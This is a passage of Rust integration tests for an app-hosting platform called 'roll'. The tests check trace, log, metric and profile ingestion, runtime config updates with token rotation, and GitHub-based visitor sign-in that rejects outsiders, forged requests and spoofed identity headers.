    assert_eq!(line["instance"].as_str(), Some(format!("{inst}-sc-db-proxy").as_str()), "{line}");
    assert!(!log.to_string().contains("sk_live"), "a value never goes in the log");
}

/// Traces: turned on, an environment's instances get the OpenTelemetry SDK's variables pointing
/// at roll; what they send (OTLP JSON here) reads back as recent traces and as one trace's
/// spans; another token is a 404; turned off, the variables go.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn traces_sent_by_instances_read_back() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"traces": true}))).await;
    assert_eq!((st, &e["traces"]), (StatusCode::OK, &json!(true)), "{e}");
    let (_, vars) = call(&w.api, "GET", &format!("{env}/variables/values"), None).await;
    assert_eq!((vars["OTEL_SERVICE_NAME"].as_str(), vars["OTEL_EXPORTER_OTLP_PROTOCOL"].as_str(), vars["OTEL_METRICS_EXPORTER"].as_str()), (Some("api"), Some("http/protobuf"), Some("otlp")), "{vars}");
    // Its token is a credential: sealed, never in an answer (the instances still get it).
    assert!(vars.get("OTEL_EXPORTER_OTLP_ENDPOINT").is_none(), "{vars}");
    let (_, listed) = call(&w.api, "GET", &format!("{env}/variables"), None).await;
    let token = w.apps.store.trace_token(&id, "production").unwrap().unwrap();
    assert!(!listed.to_string().contains(&token), "{listed}");
    // On the apps listener (public traffic's, never the API's).
    let path = format!("/_roll/otlp/{id}/production/{token}/v1/traces");
    let post = |path: String, body: Value| {
        let req = Request::builder().method("POST").uri(path).header("host", "anything.example").header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        let public = w.public.clone();
        async move {
            let r = public.oneshot(req).await.unwrap();
            let st = r.status();
            (st, serde_json::from_slice::<Value>(&r.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let (t, root, child) = ("a1".repeat(16), "b2".repeat(8), "c3".repeat(8));
    let ms = 1_000_000u64;
    let body = json!({ "resourceSpans": [{ "resource": { "attributes": [{ "key": "service.name", "value": { "stringValue": "api" } }] }, "scopeSpans": [{ "spans": [
        { "traceId": t, "spanId": root, "name": "GET /items", "startTimeUnixNano": (1_700_000_000_000 * ms).to_string(), "endTimeUnixNano": (1_700_000_000_120 * ms).to_string() },
        { "traceId": t, "spanId": child, "parentSpanId": root, "name": "SELECT items", "startTimeUnixNano": (1_700_000_000_010 * ms).to_string(), "endTimeUnixNano": (1_700_000_000_090 * ms).to_string(), "status": { "code": 2 } },
    ] }] }] });
    let (st, v) = post(path, body.clone()).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let (st, _) = post(format!("/_roll/otlp/{id}/production/rlx_nope/v1/traces"), body.clone()).await;
    assert_eq!(st, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/otlp/{id}/production/{token}/v1/traces"), Some(body)).await.0, StatusCode::NOT_FOUND, "not on the API");
    let (_, list) = call(&w.api, "GET", &format!("{env}/traces?minutes=60"), None).await;
    assert_eq!(list["traces"][0], json!({ "trace": t, "name": "GET /items", "service": "api", "start_ms": 1_700_000_000_000u64, "ms": 120, "spans": 2, "error": true }), "{list}");
    let (_, one) = call(&w.api, "GET", &format!("{env}/traces/{t}"), None).await;
    assert_eq!((one["spans"][0]["name"].as_str(), one["spans"][1]["parent"].as_str()), (Some("GET /items"), Some(root.as_str())), "{one}");
    // The proxy's own span: under the client's traceparent, the app's parent, its wake a child.
    let h = host(&svc["environments"][0]["url"]);
    let client_trace = "4bf92f3577b34da6a3ce929d0e0e4736";
    w.apps.live(&id, "production").sleep().await;
    let req = Request::builder().uri("/items/42").header("host", h.clone()).header("traceparent", format!("00-{client_trace}-00f067aa0ba902b7-01")).body(Body::empty()).unwrap();
    let r = w.public.clone().oneshot(req).await.unwrap();
    let app: Value = serde_json::from_slice(&r.into_body().collect().await.unwrap().to_bytes()).unwrap();
    let seen = app["traceparent"].as_str().unwrap_or("").to_string();
    assert!(seen.starts_with(&format!("00-{client_trace}-")) && !seen.contains("00f067aa0ba902b7"), "the app's parent is the proxy's span: {app}");
    let (_, one) = call(&w.api, "GET", &format!("{env}/traces/{client_trace}"), None).await;
    let spans = one["spans"].as_array().cloned().unwrap_or_default();
    let proxy = spans.iter().find(|s| s["service"] == "roll" && s["name"] == "GET /items/:id").unwrap_or_else(|| panic!("{one}"));
    assert_eq!((proxy["parent"].as_str(), proxy["span"].as_str()), (Some("00f067aa0ba902b7"), seen.split('-').nth(2)), "{one}");
    assert!(spans.iter().any(|s| s["name"] == "roll wake" && s["parent"] == proxy["span"]), "a cold start's wait: {one}");
    // Its access line names the trace (the line opens its waterfall).
    let mut access = Vec::new();
    for _ in 0..50 {
        access = w.apps.logs.follow(&format!("http:{id}/production"), 50).0.into_iter().map(|l| l.text).collect::<Vec<_>>();
        if access.iter().any(|l| l.contains(&format!("\"trace\":\"{client_trace}\""))) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(access.iter().any(|l| l.contains(&format!("\"trace\":\"{client_trace}\""))), "the access line carries its trace: {access:?}");
    // Logs into the environment's own log (its level and trace id readable there), metrics as
    // series: a counter's rate a second.
    let logs = json!({ "resourceLogs": [{ "resource": { "attributes": [{ "key": "service.name", "value": { "stringValue": "api" } }] }, "scopeLogs": [{ "logRecords": [
        { "timeUnixNano": "1700000000000000000", "severityNumber": 17, "body": { "stringValue": "payment failed" }, "traceId": t, "spanId": root, "attributes": [{ "key": "order", "value": { "intValue": "42" } }] },
    ] }] }] });
    let otlp = |signal: &str, body: Value| post(format!("/_roll/otlp/{id}/production/{token}/v1/{signal}"), body);
    assert_eq!(otlp("logs", logs).await.0, StatusCode::OK);
    let (_, lines) = call(&w.api, "GET", &format!("{env}/logs?level=error&tail=20"), None).await;
    let line: Value = lines.as_array().unwrap().iter().filter_map(|l| serde_json::from_str::<Value>(l["text"].as_str()?).ok()).find(|l| l["msg"] == "payment failed").unwrap_or_else(|| panic!("{lines}"));
    assert_eq!((line["trace_id"].as_str(), line["order"].as_str()), (Some(t.as_str()), Some("42")), "{line}");
    let now = code_sql::now_ms() as u64 * 1_000_000;
    let counter = |n: u64, at: u64| json!({ "resourceMetrics": [{ "scopeMetrics": [{ "metrics": [{ "name": "http.requests", "unit": "1", "sum": { "aggregationTemporality": 2, "isMonotonic": true, "dataPoints": [{ "asInt": n.to_string(), "timeUnixNano": at.to_string() }] } }] }] }] });
    assert_eq!(otlp("metrics", counter(100, now - 120_000_000_000)).await.0, StatusCode::OK);
    assert_eq!(otlp("metrics", counter(160, now - 60_000_000_000)).await.0, StatusCode::OK);
    assert_eq!(otlp("profiles", json!({})).await.0, StatusCode::NOT_FOUND);
    let (_, m) = call(&w.api, "GET", &format!("{env}/app-metrics?minutes=30"), None).await;
    let s = &m["series"][0];
    assert_eq!((s["name"].as_str(), s["shows"].as_str()), (Some("http.requests"), Some("per_second")), "{m}");
    assert_eq!(s["points"].as_array().and_then(|p| p.last()).map(|p| p[1].clone()), Some(json!(1.0)), "60 more in 60 s: {m}");
    call(&w.api, "PUT", &env, Some(json!({"traces": false}))).await;
    let (_, vars) = call(&w.api, "GET", &format!("{env}/variables/values"), None).await;
    assert!(vars.get("OTEL_SERVICE_NAME").is_none(), "{vars}");
    // OpenTelemetry with no code (`build.otel`): a Node build gets the agent in its image, and its
    // instances start it (joined to the app's own `NODE_OPTIONS`) only while traces are on.
    let make = json!({ "project": w.project, "name": "web", "source": {"kind": "repo", "repo": "acme/site"}, "build": {"otel": true}, "variables": {"NODE_OPTIONS": "--max-old-space-size=256"} });
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(make)).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["plan"]["otel"].as_str()), (Some("active"), Some("node")), "{d}");
    assert!(d["plan"]["dockerfile"].as_str().unwrap().contains("@opentelemetry/auto-instrumentations-node@"), "{d}");
    let h = host(&svc["environments"][0]["url"]);
    let node_options = || async {
        // Woken by a visit: what its running instance was started with.
        visit(&w, &h, "/").await;
        let tpl = w.apps.live(&id, "production").template().unwrap();
        let name = w.fake.instances(&id).into_iter().find(|(_, dep, s)| *dep == tpl.deployment && *s == FakeState::Running).map(|(n, ..)| n).expect("a running instance");
        w.fake.spec(&name).unwrap().vars.into_iter().find(|(k, _)| k == "NODE_OPTIONS").map(|(_, v)| v)
    };
    assert_eq!(node_options().await.as_deref(), Some("--max-old-space-size=256"), "off without traces");
    let env = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PUT", &env, Some(json!({"traces": true}))).await;
    let (_, r) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    // The live template moves to the new deployment a moment after it settles on a loaded host.
    let want = Some(format!("--max-old-space-size=256 --require {}", apps_build::otel::NODE_REQUIRE));
    let mut got = None;
    for _ in 0..500 {
        got = node_options().await;
        if got == want {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(got, want);
}

/// A service with `run.profiling`, live: its id, its production environment on the API, where
/// its instances push (their `ROLL_PROFILE_URL`, as a path on the apps listener) and the live
/// deployment.
async fn profiled(w: &World) -> (String, String, String, String) {
    let (svc, _) = image_service(w, "api", json!({"port": 80, "profiling": true})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "ROLL_PROFILE_URL,ROLL_DEPLOYMENT"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d = settled(w, &id, "production", d["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    let url = body["vars"]["ROLL_PROFILE_URL"].as_str().unwrap_or_else(|| panic!("{body}")).trim_start_matches("http://127.0.0.1:7070").to_string();
    let dep = body["vars"]["ROLL_DEPLOYMENT"].as_str().unwrap().to_string();
    (id, base, url, dep)
}

/// Continuous profiling (`run.profiling`, Cloud Profiler's): instances get a sealed
/// `ROLL_PROFILE_URL` (the apps listener, the environment's instance token); the pprof they push
/// there reads back merged, as a flamegraph, by deployment and as a pprof again. Another token is
/// a 404, and it isn't on the API.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn profiles_pushed_by_instances_read_back_merged() {
    use apps_control::pprof::{self, Kind, Stacks};
    let w = world().await;
    let (_, base, url, dep) = profiled(&w).await;
    let (_, values) = call(&w.api, "GET", &format!("{base}/variables/values"), None).await;
    assert!(values.get("ROLL_PROFILE_URL").is_none(), "sealed: {values}");
    let profile = |stacks: &[(&[&str], i64)]| {
        let mut s = Stacks::default();
        for (frames, v) in stacks {
            s.add(frames.iter().copied(), *v);
        }
        pprof::encode(Kind::Cpu, &s, 1)
    };
    let post = |path: String, body: Vec<u8>| {
        let public = w.public.clone();
        async move { public.oneshot(Request::builder().method("POST").uri(path).header("host", "anything.example").body(Body::from(body)).unwrap()).await.unwrap().status() }
    };
    assert_eq!(post(format!("{url}?deployment={dep}&instance=a"), profile(&[(&["main", "handle"], 5), (&["main", "handle", "parse"], 7)])).await, StatusCode::OK);
    assert_eq!(post(format!("{url}?deployment=dep_older&instance=b"), profile(&[(&["main", "handle", "parse"], 3)])).await, StatusCode::OK);
    let wrong = format!("{}/rlr_nope", url.rsplit_once('/').unwrap().0);
    assert_eq!(post(wrong, profile(&[(&["main"], 1)])).await, StatusCode::NOT_FOUND);
    assert_eq!(post(url.clone(), b"not a pprof".to_vec()).await, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "POST", &url, Some(json!({}))).await.0, StatusCode::NOT_FOUND, "not on the API");
    // Merged across both: main 15, handle 5 of its own, parse 10.
    let (st, fg) = call(&w.api, "GET", &format!("{base}/profiles?type=cpu&minutes=60"), None).await;
    assert_eq!((st, fg["profiles"].as_u64(), fg["unit"].as_str(), fg["flamegraph"]["total"].as_i64()), (StatusCode::OK, Some(2), Some("nanoseconds"), Some(15)), "{fg}");
    let handle = &fg["flamegraph"]["children"][0]["children"][0];
    assert_eq!((handle["name"].as_str(), handle["self"].as_i64(), handle["children"][0]["name"].as_str(), handle["children"][0]["self"].as_i64()), (Some("handle"), Some(5), Some("parse"), Some(10)), "{fg}");
    let mut seen: Vec<String> = fg["deployments"].as_array().unwrap().iter().filter_map(|d| d["deployment"].as_str().map(str::to_string)).collect();
    seen.sort();
    let mut want = vec![dep.clone(), "dep_older".to_string()];
    want.sort();
    assert_eq!(seen, want, "{fg}");
    let (_, one) = call(&w.api, "GET", &format!("{base}/profiles?deployment={dep}"), None).await;
    assert_eq!((one["profiles"].as_u64(), one["flamegraph"]["total"].as_i64()), (Some(1), Some(12)), "{one}");
    assert_eq!(call(&w.api, "GET", &format!("{base}/profiles?type=heap"), None).await.1["profiles"], json!(0));
    // The same merge as a pprof, for `go tool pprof`.
    let (st, raw) = call_raw(&w.api, "GET", &format!("{base}/profiles?format=pprof")).await;
    assert_eq!(st, StatusCode::OK);
    let (kind, merged) = pprof::decode(&raw).unwrap();
    assert_eq!((kind, merged.total()), (Kind::Cpu, 15));
}

/// What the agents roll builds in really send, replayed with their own headers (recorded once
/// from `@datadog/pprof` 5.20.1 under roll's push loop and from `pyroscope-io` 1.4.0, each
/// profiling a few lines of app: `tests/fixtures/profiles/`): Node's CPU and heap pprofs and
/// Python's gzip'd Pyroscope push are kept and read back with the app's own frames, CPU time
/// added up and heap in use averaged over its snapshots. With `run.profiling` off, or the
/// service deleted, the same push is a 404.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_agents_own_pushes_read_back() {
    let w = world().await;
    let (id, base, url, _) = profiled(&w).await;
    let fixtures = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/profiles");
    let recorded: Value = serde_json::from_slice(&std::fs::read(fixtures.join("requests.json")).unwrap()).unwrap();
    let replay = |r: &Value| {
        // As recorded, but for where it's sent: this environment's address, not the recorder's.
        let path = r["url"].as_str().unwrap().replace("/_roll/profiles/svc_rec/production/rlr_rec", &url);
        let mut req = Request::builder().method(r["method"].as_str().unwrap()).uri(path).header("host", "anything.example");
        for h in r["headers"].as_array().unwrap() {
            let (name, value) = (h[0].as_str().unwrap(), h[1].as_str().unwrap());
            if !name.eq_ignore_ascii_case("host") {
                req = req.header(name, value);
            }
        }
        let body = std::fs::read(fixtures.join(r["body"].as_str().unwrap())).unwrap();
        let public = w.public.clone();
        async move { public.oneshot(req.body(Body::from(body)).unwrap()).await.unwrap().status() }
    };
    let of = |body: &str| recorded.as_array().unwrap().iter().find(|r| r["body"] == body).unwrap_or_else(|| panic!("no {body}")).clone();
    let (cpu, heap, python) = (of("node-cpu.pb.gz"), of("node-heap.pb.gz"), of("python-push.bin"));
    assert_eq!(python["headers"].as_array().unwrap().iter().find(|h| h[0] == "content-encoding").map(|h| h[1].clone()), Some(json!("gzip")), "Pyroscope's client gzips its request");
    for r in [&cpu, &python, &heap, &heap] {
        assert_eq!(replay(r).await, StatusCode::OK, "{}", r["body"]);
    }
    // Node's and Python's CPU profiles, merged: each app's hot function is there by name.
    let (_, fg) = call(&w.api, "GET", &format!("{base}/profiles?type=cpu"), None).await;
    assert_eq!((fg["profiles"].as_u64(), &fg["deployments"]), (Some(2), &json!([{"deployment": "dep_rec", "profiles": 2}])), "{fg}");
    let frames = fg["flamegraph"].to_string();
    assert!(frames.contains("parseOrders") && frames.contains("parse_orders") && fg["flamegraph"]["total"].as_i64() > Some(1_000_000_000), "{fg}");
    // The heap snapshot sent twice is still one heap's worth in use.
    let one = apps_control::pprof::decode(&std::fs::read(fixtures.join("node-heap.pb.gz")).unwrap()).unwrap().1.total();
    let (_, fg) = call(&w.api, "GET", &format!("{base}/profiles?type=heap"), None).await;
    assert!(one > 0);
    assert_eq!((fg["profiles"].as_u64(), fg["unit"].as_str(), fg["flamegraph"]["total"].as_i64()), (Some(2), Some("bytes"), Some(one)), "{fg}");
    // Profiling turned off: its instances' pushes are refused, as a deleted service's are.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"profiling": false}}))).await;
    assert_eq!(replay(&cpu).await, StatusCode::NOT_FOUND);
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"profiling": true}}))).await;
    assert_eq!(replay(&cpu).await, StatusCode::OK);
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(replay(&python).await, StatusCode::NOT_FOUND);
}

/// Runtime config (Vercel's Edge Config): an environment's values, read by its instances at
/// `ROLL_CONFIG_URL` (a token URL, sealed) and changed without a deploy; a long poll waits for the
/// next version; a wrong token reads nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn runtime_config_changes_without_a_deploy() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"config": {"bad key": 1}}))).await.0, StatusCode::BAD_REQUEST);
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"config": {"new_checkout": true, "banner": "Sale"}}))).await;
    assert_eq!((st, &e["config"]["banner"], &e["config_version"]), (StatusCode::OK, &json!("Sale"), &json!(1)), "{e}");
    // A deploy gives its instances the address (once; never again for a change).
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "ROLL_CONFIG_URL"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    let url = body["vars"]["ROLL_CONFIG_URL"].as_str().unwrap_or_else(|| panic!("{body}")).to_string();
    assert!(!call(&w.api, "GET", &format!("{base}/variables"), None).await.1.to_string().contains(&url), "sealed");
    let path = url.trim_start_matches("http://127.0.0.1:7070").to_string();
    let read = |path: String, etag: Option<&'static str>| {
        let public = w.public.clone();
        async move {
            let mut b = Request::builder().uri(path);
            if let Some(t) = etag {
                b = b.header("if-none-match", t);
            }
            let resp = public.oneshot(b.body(Body::empty()).unwrap()).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let (st, v) = read(path.clone(), None).await;
    assert_eq!((st, &v["config"]["new_checkout"], &v["version"]), (StatusCode::OK, &json!(true), &json!(1)), "{v}");
    // A change, no deploy: a long poll at version 1 gets version 2.
    let waiting = tokio::spawn(read(format!("{path}?wait=10"), Some("\"1\"")));
    assert_eq!(read(path.clone(), Some("\"1\"")).await.0, StatusCode::NOT_MODIFIED, "nothing new");
    assert!(!waiting.is_finished(), "it waits");
    call(&w.api, "PUT", &base, Some(json!({"config": {"new_checkout": false}}))).await;
    let (st, v) = waiting.await.unwrap();
    assert_eq!((st, &v["config"]["new_checkout"], &v["version"]), (StatusCode::OK, &json!(false), &json!(2)), "{v}");
    let wrong = format!("{}xx", path);
    assert_eq!(read(wrong, None).await.0, StatusCode::NOT_FOUND);
    // Emptied, the same address answers (running instances keep it), with nothing in it.
    call(&w.api, "PUT", &base, Some(json!({"config": null}))).await;
    let (st, v) = read(path.clone(), None).await;
    assert_eq!((st, &v["config"], &v["version"]), (StatusCode::OK, &Value::Null, &json!(3)), "{v}");
    // Rotated (a leaked address): the old one still reads while the instances started with it
    // run, and the new one reads too.
    let (st, e) = call(&w.api, "POST", &format!("{base}/config/rotate"), None).await;
    assert!(st == StatusCode::OK && e["config_rotated_at"].is_i64(), "{e}");
    assert_eq!(read(path.clone(), None).await.0, StatusCode::OK, "its instances still run with it");
    assert_eq!(call(&w.api, "POST", &format!("{base}/config/rotate"), None).await.0, StatusCode::CONFLICT, "not twice before a deploy");
    let secret = w.apps.store.runtime_config_token(&id, "production").unwrap().unwrap();
    let new = format!("{}/{secret}", path.rsplit_once('/').unwrap().0);
    assert_ne!(new, path);
    assert_eq!(read(new.clone(), None).await.0, StatusCode::OK);
    // Its token is apps' own kind of roll secret, checksummed; found leaked, it's rotated and a
    // redeploy hands out the next.
    assert!(secret.starts_with("rlr_") && roll_auth::credentials::checksum_ok(&secret), "{secret}");
    let before = call(&w.api, "GET", &base, None).await.1["config_rotated_at"].clone();
    assert!(w.apps.revoke_leaked_address(&secret).unwrap().ends_with("runtime config address"));
    assert_ne!(call(&w.api, "GET", &base, None).await.1["config_rotated_at"], before, "rotated");
    // A deleted service's (kept for a restore) answers nothing.
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(read(new, None).await.0, StatusCode::NOT_FOUND);
}

/// Signing visitors in through a provider (`access.sso`; Cloud Run's IAP, Cloudflare Access): a
/// page load with no session goes to roll's sign-in with GitHub carrying a request signed for this
/// environment and page; whoever the provider vouches for and `allow` names (a domain, an email,
/// a GitHub organisation) gets a one-use ticket to it and a session; anyone else is refused in
/// words, and so is a request tampered with; taking them out of `allow` ends their session.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_provider_signs_visitors_in_by_their_domain_or_organisation() {
    let w = world_with(|c| c.visitor_recheck = Duration::ZERO).await;
    struct Start;
    impl apps_control::integrations::VisitorSignIn for Start {
        fn start_url(&self, provider: &str, request: &str, orgs: bool) -> Option<String> {
            Some(format!("https://api.roll.test/v1/accounts/oauth/{provider}/visit?r={request}{}", if orgs { "&orgs=1" } else { "" }))
        }
    }
    let (svc, _) = image_service(&w, "wiki", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    let env = format!("/v1/apps/services/{id}/environments/production");
    let sso = json!({"access": {"sso": {"provider": "github", "allow": ["@Acme.com", "org:roll-sh"]}}});
    assert_eq!(call(&w.api, "PUT", &env, Some(sso.clone())).await.0, StatusCode::CONFLICT, "no sign-in on this node yet");
    w.apps.set_visitor_sign_in(Arc::new(Start));
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"access": {"sso": {"provider": "google", "allow": ["org:roll-sh"]}}}))).await.0, StatusCode::BAD_REQUEST, "organisations are GitHub's");
    let (st, e) = call(&w.api, "PUT", &env, Some(sso)).await;
    assert_eq!((st, &e["sso"]["allow"]), (StatusCode::OK, &json!(["@acme.com", "org:roll-sh"])), "{e}");
    let get = |path: String, cookie: Option<String>| {
        let mut r = Request::builder().uri(path).header("host", h.clone()).header("accept", "text/html");
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(r.body(Body::empty()).unwrap()).await.unwrap();
            (resp.status(), resp.headers().clone())
        }
    };
    let (st, hd) = get("/pages/home?x=1".into(), None).await;
    let start = hd["location"].to_str().unwrap().to_string();
    let state = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert!(st == StatusCode::FOUND && start.starts_with("https://api.roll.test/v1/accounts/oauth/github/visit?r=") && start.ends_with("&orgs=1"), "{start}");
    let request = start.split("r=").nth(1).unwrap().trim_end_matches("&orgs=1").to_string();
    let who = |email: &str, orgs: &[&str]| apps_control::integrations::SsoVisitor { provider: "github".into(), subject: "7".into(), email: email.into(), orgs: orgs.iter().map(|o| o.to_string()).collect(), hosted_domain: None, groups: vec![] };
    // Turned away: someone else, a tampered request, another provider's sign-in.
    let no = w.apps.admit_visitor(&request, &who("eve@evil.example", &["other"])).await.unwrap_err();
    assert!(no.contains("eve@evil.example"), "{no}");
    assert!(w.apps.admit_visitor(&request, &who("eve@evil.example", &["other"])).await.is_err());
    let mut forged = request.clone();
    forged.replace_range(0..2, "AA");
    assert!(w.apps.admit_visitor(&forged, &who("ann@acme.com", &[])).await.is_err());
    assert!(w.apps.admit_visitor(&request, &apps_control::integrations::SsoVisitor { provider: "google".into(), ..who("ann@acme.com", &[]) }).await.is_err());
    // A member of the organisation, whatever their email: a ticket back to the page they wanted.
    assert!(w.apps.admit_visitor(&request, &who("bob@elsewhere.example", &["roll-sh"])).await.is_ok());
    let back = w.apps.admit_visitor(&request, &who("ann@acme.com", &[])).await.unwrap();
    let path = back.split_once(&h).map(|(_, p)| p.to_string()).unwrap_or_else(|| panic!("on the environment's host: {back}"));
    let path = path.trim_start_matches(|c: char| c == ':' || c.is_ascii_digit()).to_string();
    let (st, hd) = get(path.clone(), Some(state.clone())).await;
    assert_eq!((st, hd["location"].to_str().unwrap()), (StatusCode::FOUND, "/pages/home?x=1"));
    let session = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert_eq!(get("/".into(), Some(session.clone())).await.0, StatusCode::OK, "in with the session");
    // The app is told who, and nothing a visitor sends can say otherwise.
    let seen = w.public.clone().oneshot(Request::get("/").header("host", h.as_str()).header("cookie", session.as_str()).header("x-roll-visitor", "ceo@acme.com").body(Body::empty()).unwrap()).await.unwrap();
    let seen: Value = serde_json::from_slice(&seen.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(seen["visitor"], "ann@acme.com", "{seen}");
    // And a token it can check against the key its hosts serve, for the origin asked.
    let jwks = w.public.clone().oneshot(Request::get("/__roll/jwks.json").header("host", h.as_str()).body(Body::empty()).unwrap()).await.unwrap();
    let jwks: Value = serde_json::from_slice(&jwks.into_body().collect().await.unwrap().to_bytes()).unwrap();
    let jwt = seen["visitor_jwt"].as_str().unwrap_or_else(|| panic!("{seen}"));
    {
        use base64::Engine;
        use p256::ecdsa::signature::Verifier;
        let d = |s: &str| base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(s).unwrap();
        let k = &jwks["keys"][0];
        let point = p256::EncodedPoint::from_affine_coordinates(d(k["x"].as_str().unwrap()).as_slice().into(), d(k["y"].as_str().unwrap()).as_slice().into(), false);
        let (input, sig) = jwt.rsplit_once('.').unwrap();
        assert!(p256::ecdsa::VerifyingKey::from_encoded_point(&point).unwrap().verify(input.as_bytes(), &p256::ecdsa::Signature::from_slice(&d(sig)).unwrap()).is_ok());
        let claims: Value = serde_json::from_slice(&d(input.split('.').nth(1).unwrap())).unwrap();
        assert_eq!((claims["email"].as_str(), claims["aud"].as_str(), claims["sub"].as_str()), (Some("ann@acme.com"), Some(format!("http://{h}").as_str()), Some("sso:github:7")), "{claims}");
    }
    // Signing out: the session ends and its cookie goes.
    let (st, hd) = get("/__roll/logout".into(), Some(session.clone())).await;
    assert!(st == StatusCode::OK && hd["set-cookie"].to_str().unwrap().contains("Max-Age=0"));
    assert_eq!(get("/".into(), Some(session.clone())).await.0, StatusCode::FOUND, "signed out");
    assert_eq!(get(path, Some(state.clone())).await.0, StatusCode::UNAUTHORIZED, "a ticket opens one session");
    // Bob's ticket, its link handed to another browser: nothing.
    let bob = w.apps.admit_visitor(&request, &who("bob@elsewhere.example", &["roll-sh"])).await.unwrap();
    let bob = bob.split_once(&h).map(|(_, p)| p.trim_start_matches(|c: char| c == ':' || c.is_ascii_digit()).to_string()).unwrap();
    assert_eq!(get(bob, None).await.0, StatusCode::UNAUTHORIZED, "only in the browser it began in");
    // Who's signed in, the log of who came and who was turned away (once in ten minutes each),
    // and signing one person out: their session ends now.
    let again = w.apps.admit_visitor(&request, &who("ann@acme.com", &[])).await.unwrap();
    let again = again.split_once(&h).map(|(_, p)| p.trim_start_matches(|c: char| c == ':' || c.is_ascii_digit()).to_string()).unwrap();
    let (_, hd) = get(again, Some(state.clone())).await;
    let ann_session = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert_eq!(get("/".into(), Some(ann_session.clone())).await.0, StatusCode::OK);
    let (_, vs) = call(&w.api, "GET", &format!("{env}/visitors"), None).await;
    let ann = vs.as_array().unwrap().iter().find(|v| v["who"] == "ann@acme.com").cloned().unwrap_or_else(|| panic!("{vs}"));
    assert_eq!((ann["how"].as_str(), ann["entry"].as_str()), (Some("github"), Some("@acme.com")), "{vs}");
    let (_, ev) = call(&w.api, "GET", "/v1/apps/events?after=0", None).await;
    let count = |k: &str| ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == k).count();
    assert_eq!((count("visit.denied"), count("visit.admitted") >= 2), (1, true), "{ev}");
    assert_eq!(call(&w.api, "DELETE", &format!("{env}/visitors/{}", ann["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(get("/".into(), Some(ann_session)).await.0, StatusCode::FOUND, "signed out from the dashboard");
    assert_eq!(call(&w.api, "DELETE", &format!("{env}/visitors/0123456789abcdef"), None).await.0, StatusCode::NOT_FOUND);
    // `@acme.com` gone from allow: Ann's session ends.
    call(&w.api, "PUT", &env, Some(json!({"access": {"sso": {"provider": "github", "allow": ["org:roll-sh"]}}}))).await;
    assert_eq!(get("/".into(), Some(session)).await.0, StatusCode::FOUND, "back to signing in");
    // CORS preflights to the paths it names reach the app past the gate; nothing else does.
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"preflight": ["/api/*"]}))).await;
    assert_eq!((st, &e["preflight"]), (StatusCode::OK, &json!(["/api/*"])), "{e}");
    let options = |path: &'static str, preflight: bool| {
